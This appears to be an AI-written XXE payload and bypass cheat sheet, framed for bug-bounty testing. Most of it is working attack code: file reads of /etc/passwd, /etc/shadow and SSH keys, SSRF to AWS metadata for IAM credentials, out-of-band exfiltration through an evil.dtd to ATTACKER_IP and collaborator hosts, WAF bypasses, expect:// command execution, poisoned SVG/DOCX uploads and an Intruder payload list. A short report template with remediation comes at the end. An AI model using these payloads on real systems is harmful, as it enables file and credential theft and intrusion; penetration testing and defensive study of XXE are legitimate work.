Here is the **XXE (XML External Entity) payload and bypass reference** in English, using the same grouped plain-text format as the previous lists. Replace `ATTACKER_IP`, `COLLABORATOR_DOMAIN`, `TARGET`, and `OAST_HOST` with your own values.

**Core rule before testing:** an XXE finding is not complete at `file:///etc/passwd` reflected in the response. Real-world parsers rarely echo entity content back. **Blind XXE via parameter entities and external DTDs is the most transferable skill** — the OOB-Or-It-Didn't-Happen gate applies. Confirm blind cases with a DNS/HTTP callback before concluding anything. Also note that many frameworks pick their parser from `Content-Type`; a JSON-only endpoint will often parse XML if you change the header to `application/xml`.


## 1. In-Band File Read — Baseline (Reflected Output)

The canonical XXE proof. `DOCTYPE` must appear **after** the XML declaration and **before** the root element; anywhere else is a parse error, not an exploit.

**Linux `/etc/passwd`:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data><value>&xxe;</value></data>
```

**Windows `win.ini`:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<data><value>&xxe;</value></data>
```

**With `ELEMENT ANY` (some parsers require it):**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

**PortSwigger stock-check pattern:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

Source: TORCH XXE wiki in-band payload; armourinfosec Payloads.md in-band file disclosure and PortSwigger stock-check pattern.

**High-value follow-up files (once confirmed):**

```text
file:///etc/hostname
file:///proc/self/environ
file:///proc/self/cmdline
file:///etc/passwd
file:///etc/shadow
file:///home/user/.ssh/id_rsa
file:///root/.bash_history
```

`/etc/hostname` is short, single-line, and safe to paste into a report; `/proc/self/environ` often contains credentials; `/etc/passwd` proves arbitrary read. **Caveat:** files containing `<`, `&`, or `]]>` break XML parsing when substituted — a config-file read may fail silently even though the read succeeded. Use the PHP base64 filter or OOB exfiltration for binary-unsafe content.


## 2. SSRF via XXE — Internal Network and Cloud Metadata

Point the entity at an internal URL instead of a file. The parser makes the request from inside the perimeter.

**Internal admin panel:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://192.168.0.68/admin">]>
<data><value>&xxe;</value></data>
```

**AWS metadata (IAM credentials):**

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<data><value>&xxe;</value></data>
```

**Port scanning via XXE — iterate ports with Intruder:**

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:PORT/">]>
<data><value>&xxe;</value></data>
```

```text
PORT payloads: 22, 80, 443, 3306, 6379, 8080, 8443, 9200, 27017
```

Responses with non-default length indicate open services.

**Redis via gopher (if handler enabled):**

```xml
<!ENTITY redis SYSTEM "gopher://127.0.0.1:6379/_*1%0d%0a...">
```

Source: TORCH SSRF payload; armourinfosec SSRF section; Wiz CVE-2026-40882 SSRF pivot to metadata endpoint; transilienceai cheat sheet SSRF block; port-scanning guidance; gopher Redis example.


## 3. Blind XXE — Out-of-Band Interaction (Regular Entity)

When nothing is reflected, stop trying to read the answer and prove the parser reached out. A DNS lookup or HTTP hit on your collaborator is the finding.

**Basic OOB trigger:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://COLLABORATOR_DOMAIN/">]>
<data><value>&xxe;</value></data>
```

**PortSwigger blind XXE with OOB interaction:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://test.burpcollaborator.net">]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

A DNS lookup or HTTP hit on the collaborator domain is the finding.

Source: TORCH OOB trigger; armourinfosec blind OOB detection; PortSwigger blind XXE lab pattern.


## 4. Blind XXE — Parameter Entities (Bypassing Body-Level Filters)

When the application validates the document against a schema or rejects entity references in element content, a **parameter entity (`%`)** is declared and referenced entirely within the DTD — it never touches the body the application inspects.

**Minimal parameter-entity OOB:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://COLLABORATOR_DOMAIN/"> %xxe;]>
<stockCheck>
  <productId>1</productId>
  <storeId>1</storeId>
</stockCheck>
```

The `%xxe;` immediately after the declaration forces resolution. The body is completely ordinary, so schema validation passes.

Source: armourinfosec blind XXE with parameter entities; PortSwigger "Blind XXE with out-of-band interaction via XML parameter entities" lab.


## 5. Blind XXE — OOB Data Exfiltration (Full Chain)

This turns a blind interaction into an actual file read. Three moving parts: `%file` reads the target, `%eval` builds an entity declaration embedding `%file;` in a URL, and referencing `%exfiltrate;` makes the request.

**Attacker-side DTD (`evil.dtd`):**

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oobxxe "<!ENTITY exfil SYSTEM 'http://ATTACKER_IP:1337/?d=%file;'>">
%oobxxe;
```

**Payload (pulls the external DTD):**

```xml
<?xml version="1.0"?>
<!DOCTYPE x SYSTEM "http://ATTACKER_IP:1337/evil.dtd">
<x>&exfil;</x>
```

**Inline parameter-entity version (no external DTD):**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY % exfiltrate SYSTEM 'http://COLLABORATOR_DOMAIN/?x=%file;'>">
%eval;
%exfiltrate;
]>
```

**Key constraints:** read single-line files (`/etc/hostname`, not `/etc/passwd`) — newlines break the URL. Many parsers refuse to define entities inside the internal subset; when that happens, host the middle lines in an external DTD and pull it in. `%` inside an entity value must be written as `&#x25;` — this is required by the XML specification, not obfuscation.

Source: TORCH OOB exfiltration full chain; armourinfosec OOB exfiltration and constraints; PayloadsAllTheThings "XXE OOB with DTD and PHP filter".


## 6. Blind XXE — Error-Based (No Outbound Egress)

When egress is blocked but the parser's error messages are visible, trigger a parse error that includes file content.

**Remote DTD error-based:**

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

**Local DTD repurposing (no external DTD, no egress):** load an existing DTD on disk, override one of its entities with the error-based payload, then invoke the DTD so the parser processes the redefined entity.

```xml
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

**Linux local DTD candidates to try:**

```text
/usr/share/yelp/dtd/docbookx.dtd
/usr/share/xml/fontconfig/fonts.dtd
/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd
/usr/local/app/schema.dtd
```

Source: WSTG error-based local DTD example; PortSwigger "Exploiting XXE to retrieve data by repurposing a local DTD" lab with `docbookx.dtd`; PortSwigger blind XXE error-based section.


## 7. WAF and Filter Bypass — Encoding, Case, and Syntax Variation

**UTF-16 encoded body (defeats byte-level signature matching on `DOCTYPE`/`SYSTEM`):**

```text
Convert the entire XML body to UTF-16LE, and set the prolog to:
<?xml version="1.0" encoding="UTF-16"?>
```

Parsers detect encoding from the BOM; a filter searching ASCII `<!DOCTYPE` or `SYSTEM` will not match.

**Mixed-case `DOCTYPE`:**

```xml
<!DoCtYpE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
```

**`PUBLIC` instead of `SYSTEM`:**

```xml
<!ENTITY xxe PUBLIC "-//x//y" "http://ATTACKER_IP/evil.dtd">
```

Where `SYSTEM` is filtered, `PUBLIC` takes the same external identifier and is often missed.

**CDATA shielding around payload bytes:**

```xml
<foo><![CDATA[&xxe;]]></foo>
```

**Parameter entities only declared in the external subset** (avoids internal-subset entity detection).

**UTF-7 with `+ADw-` etc.** — another parser-dependent option.

Source: redamon XXE skill encoding and DOCTYPE bypasses; armourinfosec encoding and evasion notes (UTF-16, PUBLIC, external DTD); HackTricks UTF-16/UTF-32/EBCDIC notes.


## 8. Protocol Wrappers — When `file://` and `http://` Are Blocked

Try alternate URI schemes. Support depends on the parser and language runtime.

**Java:**

```xml
<!ENTITY xxe SYSTEM "jar:file:///etc/passwd!/">
<!ENTITY xxe SYSTEM "netdoc:///etc/passwd">
<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_...">
```

`netdoc://` and `jar:` are documented Java handlers that frequently bypass `file://` blocklists.

**PHP:**

```xml
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY xxe SYSTEM "expect://id">
```

`php://filter` base64-encodes the file so binary-unsafe content survives XML parsing. `expect://` only works when the `expect` extension is loaded.

**libxml2:**

```xml
<!ENTITY xxe SYSTEM "data://text/plain;base64,...">
```

`data:` for inline base64 reflection echoes.

**Gopher protocol smuggling:**

```xml
<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_*1%0d%0a...">
```

Often blocked at the network layer, but valuable when egress allows raw TCP.

Source: redamon protocol wrappers; freebuf XXE guide (`php://filter`, `expect://`, `gopher://`); mohemiv XXE basics (`gopher://`, `php://filter`); transilienceai cheat sheet (`gopher://`, `php://filter`); Cybermes netdoc/jar handlers.


## 9. File Upload Surfaces — SVG, DOCX, XLSX, PPTX

XML-based file formats carry their own XML that the server parses after upload. These are frequently overlooked because the tester is not interacting with an obvious XML API.

**SVG (avatar / attachment / svg-to-png renderer):**

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="50">
  <text x="0" y="40">&xxe;</text>
</svg>
```

**DOCX / XLSX / PPTX — inject into `word/document.xml` or `[Content_Types].xml`:**

```bash
# Stage a baseline document
mkdir -p /tmp/poison && cd /tmp/poison
cp /path/to/baseline.docx ./poisoned.docx
unzip -o poisoned.docx -d unpack

# Edit unpack/word/document.xml — add at the top:
# <?xml version="1.0" encoding="UTF-8"?>
# <!DOCTYPE root [<!ENTITY xxe SYSTEM "http://OAST_HOST/x">]>
# then reference &xxe; in any text node.

cd unpack && zip -r ../poisoned.docx . && cd ..
```

Upload via avatar, document import, mail attachment ingestion, or document conversion API.

Source: redamon SVG and Office document payloads; Cybermes SVG and DOCX patterns; HackTricks DOCX/SVG upload notes; WSTG file upload XXE section.


## 10. Special Transports — SOAP, SAML, RSS, Webhook Ingestion

**SOAP envelope with DOCTYPE:**

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
    <d>&xxe;</d>
  </soap:Body>
</soap:Envelope>
```

**SAML ACS endpoint:** send a minimal probe with a DOCTYPE to the consumer URL. A surprising number of stacks parse and resolve entities **before signature verification**.

**RSS / Atom / OPML feeds and webhook ingestion:** the same general-entity payload often lands inside a background processor that uses different parser settings than the public surface.

Source: redamon special transports section.


## 11. Real Bug Bounty and CVE-Derived Payloads

**Rockstar Games — LFI + SSRF via XXE in emblem editor (HackerOne #347139, Critical, $1,500):** SVG-based emblem editor parsed XML server-side; chained local file read and SSRF for critical impact.

**VK.com — Blind XXE on pu.vk.com (HackerOne #296622, Medium, $500):** blind OOB XXE confirmed via DNS/HTTP callback when no content was reflected.

**Adobe Commerce CosmicSting (CVE-2024-34102):** XXE-to-RCE chain; listed in the `hunt-xxe` skill as a crown-jewel case.

**XXE in image/emblem editors is a recurring pattern** — Rockstar's emblem editor chained LFI+SSRF for critical impact; any feature that parses SVG or XML server-side is a candidate.

**XXE-to-RCE via PHP `expect://` wrapper:**

```xml
<!ENTITY xxe SYSTEM "expect://id">
```

Only when the `expect` extension is loaded; XXEinjector automates this with `--expect=ls`.

Source: TORCH real-world HackerOne table; redcat `hunt-xxe` skill crown-jewel targets and CVE reference; XXEinjector tool documentation for `expect://`.


## 12. Burp Intruder Payload List — Direct Load

Load these lines into Intruder’s Simple list, targeting XML body positions or file-upload content. Use `Grep - Match` rules: `root:x:0:0:`, `uid=`, `COLLABORATOR`, `[fonts]`.

```text
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://COLLABORATOR_DOMAIN/">]>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://COLLABORATOR_DOMAIN/"> %xxe;]>
<!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/hostname"><!ENTITY % eval "<!ENTITY % exfil SYSTEM 'http://COLLABORATOR_DOMAIN/?x=%file;'>">%eval;%exfil;]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://192.168.0.1/admin">]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "jar:file:///etc/passwd!/">]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "netdoc:///etc/passwd">]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]>
<!DoCtYpE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<!DOCTYPE foo [<!ENTITY xxe PUBLIC "-//x//y" "http://COLLABORATOR_DOMAIN/evil.dtd">]>
<!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<!DOCTYPE foo [<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">%local_dtd;]>
```

**Intruder strategy:** first send the basic in-band `file:///etc/passwd` payload. If reflected, you are done. If not, send the OOB trigger with a fresh collaborator and check for DNS/HTTP hits. If the body rejects entity references, switch to the parameter-entity block. If egress is blocked, switch to the error-based local DTD block. **Do not cycle through all payloads blindly** — each stage rules out a different confirmation channel. For port scanning via SSRF, keep the XML body constant and iterate the `PORT` value in `http://127.0.0.1:PORT/`.


## 13. Final Report Template

**Title**
XML External Entity Injection in `[endpoint]` leading to `[file read / SSRF / RCE]`

**Severity**
`[Critical / High]` — file read of sensitive config or SSRF to cloud metadata is High–Critical; blind OOB confirmation without data exfiltration is typically Medium unless chained.

**Summary**
The XML parser at `[endpoint]` resolves external entities declared in a `DOCTYPE`. An attacker can inject an entity pointing at local files or internal URLs, causing the parser to read files or make server-side requests.

**Affected Asset**
- URL: `https://[target]/[path]`
- Input: `[XML body / SVG upload / DOCX upload / SOAP envelope / SAML assertion]`
- Technique: `[In-band file read / SSRF / Blind OOB / Parameter entity / Error-based local DTD]`
- Confirmation channel: `[response reflection / DNS callback / HTTP callback / parser error message]`

**Steps to Reproduce**
1. Send the baseline in-band payload and observe `/etc/passwd` in the response.
2. If no reflection, send the OOB trigger and confirm a DNS/HTTP hit on the collaborator.
3. If the body rejects entities, switch to the parameter-entity payload.
4. If egress is blocked, switch to the error-based local DTD payload.
5. Escalate to cloud metadata (`169.254.169.254`) or internal admin panel SSRF.

**Impact**
- Read arbitrary local files: source code, configuration, credentials, SSH keys.
- SSRF to internal services and cloud metadata endpoints (IAM credentials).
- If `expect://` is loaded on PHP, direct command execution.
- DoS via entity expansion (only with explicit authorization).

**Remediation**
- Disable external entity processing in the XML parser — primary fix. Java: `disallow-doctype-decl`, `external-general-entities=false`, `external-parameter-entities=false`; PHP: `libxml_disable_entity_loader(true)`; .NET: `DtdProcessing.Prohibit`, `XmlResolver = null`; Python: `defusedxml`.
- Use JSON instead of XML where possible — JSON has no entity expansion mechanism.
- Validate XML against a strict schema; reject `DOCTYPE` declarations.
- Apply network egress filtering to prevent outbound requests to arbitrary hosts.
- Keep XML libraries patched.

**References**
- PortSwigger Web Security Academy: XXE labs (in-band file read, SSRF, blind OOB, parameter entities, error-based local DTD).
- PayloadsAllTheThings: XXE Injection.
- HackTricks: XXE.
- HackerOne: #347139 (Rockstar), #296622 (VK.com).
- CVE-2024-34102 (Adobe Commerce CosmicSting).


**Sources used for this reference**
TORCH XXE wiki (in-band, SSRF, OOB, OOB full chain, real-world HackerOne table); armourinfosec Payloads.md (in-band, SSRF, blind OOB, parameter entities, OOB exfiltration, local DTD, encoding bypass, file-upload surfaces); redamon XXE skill (protocol wrappers, encoding/DOCTYPE bypasses, special transports, SVG/DOCX payloads); PayloadsAllTheThings XXE Injection summary (PHP wrapper, XInclude, OOB DTD, WAF bypass, SVG/DOCX/XLSX, tools); WSTG error-based local DTD example; PortSwigger local DTD lab (`docbookx.dtd`); Cybermes XXE crown-jewel targets and netdoc/jar handlers; redcat `hunt-xxe` skill (attack surface signals, CVE-2024-34102).
